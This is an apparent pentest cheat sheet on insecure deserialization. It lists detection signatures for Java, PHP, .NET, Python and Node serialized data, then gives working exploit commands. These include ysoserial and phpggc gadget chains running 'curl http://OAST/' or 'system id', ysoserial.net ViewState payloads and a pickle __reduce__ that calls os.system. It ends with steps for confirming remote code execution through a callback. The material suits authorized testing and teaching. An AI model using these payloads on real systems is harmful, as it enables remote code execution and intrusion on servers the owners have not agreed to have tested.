# Insecure Deserialization

## Detect
- Serialized blobs in cookies/params/hidden fields/bodies:
  - Java: base64 starting `rO0AB` (or hex `aced0005`), `Content-Type: application/x-java-serialized-object`.
  - PHP: `O:8:"stdClass":...`, `a:2:{...}` (from `unserialize()`).
  - .NET: ViewState (`/wEPD...`), `BinaryFormatter`, `__VIEWSTATE` (check MAC on/off), JSON.NET `$type`.
  - Python: base64 pickle (`gAS`/`gASV`), YAML `!!python/object`.
  - Node: `_$$ND_FUNC$$_` (node-serialize).

## Exploit (use the RIGHT tool — do NOT hand-write gadget chains)
- Java: **ysoserial** — `java -jar ysoserial.jar CommonsCollections6 'curl http://OAST/'` (pick the gadget matching the classpath: CommonsCollections1-7, Spring1/2, ROME, Hibernate, etc.). Deliver the blob where the app deserializes it.
- PHP: **phpggc** — `phpggc Laravel/RCE1 system id`, `phpggc Monolog/RCE1 ...`. Or craft a POP chain around a `__wakeup`/`__destruct` magic method with a useful gadget.
- .NET ViewState: if MAC is OFF or the machineKey is known/leaked -> **ysoserial.net** `-p ViewState -g TypeConfuseDelegate -c "cmd"`; check with **badsecrets** whether the ViewState MAC key is a known/default key.
- Python pickle: a `__reduce__` returning `(os.system, ('id',))` — only if the app pickles untrusted input.

## Verify
- OAST callback or command output (`id`/`whoami`) from the deserialization sink = confirmed RCE. If .NET ViewState MAC is ENABLED and the key is unknown, it is NOT exploitable — report as informational, don't claim RCE.
